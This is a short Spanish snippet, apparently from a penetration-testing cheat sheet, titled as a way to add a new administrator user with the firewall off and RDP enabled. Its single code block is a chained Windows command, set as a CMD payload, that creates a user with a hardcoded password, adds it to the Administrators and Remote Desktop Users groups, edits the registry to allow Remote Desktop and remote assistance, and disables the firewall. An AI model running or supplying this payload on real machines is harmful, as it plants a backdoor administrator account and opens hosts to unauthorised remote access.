Nuevo usuario de administración, con el firewall Off y RDP:

```
set CMD "net user villadangos Villadangos123 /add & net localgroup administrators villadangos /add & net localgroup \"Remote Desktop Users\" 	villadangos /add & reg add \"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f & reg add \"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server\" /v fAllowToGetHelp /t REG_DWORD /d 1 /f & netsh firewall set opmode disable"
```